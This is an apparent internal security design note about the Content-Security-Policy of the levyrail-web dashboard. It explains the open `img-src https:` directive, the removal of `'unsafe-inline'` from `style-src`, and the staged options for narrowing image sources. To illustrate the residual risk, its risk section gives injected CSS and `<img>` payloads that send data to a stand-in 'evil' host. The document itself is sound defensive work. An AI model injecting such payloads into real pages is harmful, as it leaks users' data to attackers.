# Dashboard CSP: what is open, why, and how to close it

Owner: C2 (render.yaml, apps/web). Origin: C4's nit on #967. Step 1 below is done: `'unsafe-inline'` is gone from `levyrail-web`.

## Where we are

`levyrail-web` (`render.yaml`, header rule `/*`):

```
default-src 'self'; script-src 'self' https://challenges.cloudflare.com;
frame-src https://challenges.cloudflare.com; connect-src 'self';
img-src 'self' data: https:; style-src 'self'; base-uri 'none';
form-action 'self' https://accounts.google.com https://github.com;
object-src 'none'; frame-ancestors 'none'
```

The landing site that is deployed on Cloudflare Pages (`infra/landing/public/_headers`) is already
strict (`img-src 'self'`, `style-src 'self'`) and is not part of this list. The older
`levyrail-landing` service in `render.yaml` still has `style-src 'unsafe-inline'`; it goes away with
the Render clean-up in `docs/runbook/landing-cloudflare-pages.md` §G, so it is not worth a header change.

One directive is still wider than we would like on the dashboard (`style-src` was the other; see step 1):

| Directive        | Why it is open today                                                                                                                       | What it allows                                                                                                 |
| ---------------- | ------------------------------------------------------------------------------------------------------------------------------------------ | -------------------------------------------------------------------------------------------------------------- |
| `img-src https:` | The white-label client report shows the agency's own logo (`logo_url`, F3 §3). The API stores only `https` URLs of at most 500 characters. | A GET to any https host, with the URL chosen by whoever can write markup that reaches an image or CSS `url()`. |

## The risk that is left

While `style-src` allowed `'unsafe-inline'`, injected CSS (`background:url(https://evil/?x)`, which can
send attribute values chosen by CSS selectors) could also leave through `img-src https:`. That path
is closed. An injected `<img src="https://evil/?x">` still needs only `img-src https:`. So **if** an
attacker ever gets HTML injected into a dashboard page, data can leave to a host we do not control.
`connect-src 'self'` and `script-src` do not stop that.

There is no known injection path today: `apps/web/src` has no `dangerouslySetInnerHTML`; React
escapes text; `accent_color` is validated as `#rrggbb` (API and web); `logo_url` is validated as an
https URL and only ever used as an `<img src>`; the report footer is rendered as text. This is
defence in depth, not a bug.

## How to close it (in this order, each step its own small PR)

1. **Done: `'unsafe-inline'` was not needed.** The built `apps/web` was served with the CSP above
   and loaded in Chromium: no "Refused to apply inline style" from the app. React 19 applies every
   `style` prop through the CSSOM (`style.setProperty` / `style[name] =` in the bundle; there is no
   `setAttribute("style")`, no `<style>` and no `dangerouslySetInnerHTML` in `apps/web/src`), and a
   CSP does not block the CSSOM. Only `ClientReport.tsx` (`--accent`) and `WalletEditor.tsx`
   (`display: block`) use `style` props. `render.yaml` now sends `style-src 'self'` and
   `infra/test/render-blueprint.test.ts` pins it exactly. What this test did not cover: the
   signed-in screens with real data and the Turnstile widget (Cloudflare lists only `script-src` and
   `frame-src` for it, and it runs in its own iframe). Check the browser console once on staging
   after the next Blueprint sync, and if something is refused, put `'unsafe-inline'` back in
   `render.yaml` and the pinned `style-src` assertion in `infra/test/render-blueprint.test.ts`
   together (they fail together by design), then replace the offending `style` prop and remove
   `'unsafe-inline'` again in both places.
   - Do not reach for a nonce or a hash: a static site has no per-response nonce, and hashes change
     on every build.
2. **Narrow `img-src` only after step 1.** Browsers enforce every CSP header they receive, so a
   second, wider rule for `/report*` could not widen the `/*` rule: the result is the
   intersection. Render matches header paths by glob, so `/*` cannot exclude one path (not
   verified against Render's docs: check before relying on it). Realistic options, each needing a
   decision (and an ADR if it changes the report or the API):
   - (a) Keep `https:` and accept the risk. Step 1 closes only the CSS path; the injected-`<img>`
     path stays open.
   - (b) Store the logo ourselves (upload, size and type limits, served from `'self'`), then use
     `img-src 'self' data:` with no outbound image request at all. This adds a surface (storage,
     content-type checks, SVG scripts), so it is a feature, not a header change.
   - (c) Proxy the logo through the API: avoid unless the fetch is hardened against SSRF.

   Recommendation: (a) until a customer asks for a stricter policy, then (b).

3. **Add `Content-Security-Policy-Report-Only` with a `report-uri`** only when there is somewhere
   to receive the reports; until then it would only add noise.

## Not on this list

- `frame-src https://challenges.cloudflare.com` and `script-src https://challenges.cloudflare.com`:
  required by Turnstile (ADR-005 §2.6), the only third party.
- `form-action 'self' https://accounts.google.com https://github.com` on the dashboard: OAuth sign-in
  posts a form to our own API route, which answers `303` to the provider, and Chromium applies
  `form-action` to the redirect target too. With `'self'` alone the Google and GitHub buttons do nothing
  (found on staging, 10/12/2026). Add a host here before enabling another provider that signs in by a
  form post (Apple later). The connect buttons (Slack, Notion, Shopify) are not forms: the page gets
  `{ authorize_url }` and navigates, so `form-action` does not apply. Test a real Google and a real
  GitHub sign-in in Edge or Chrome after any change to this line.
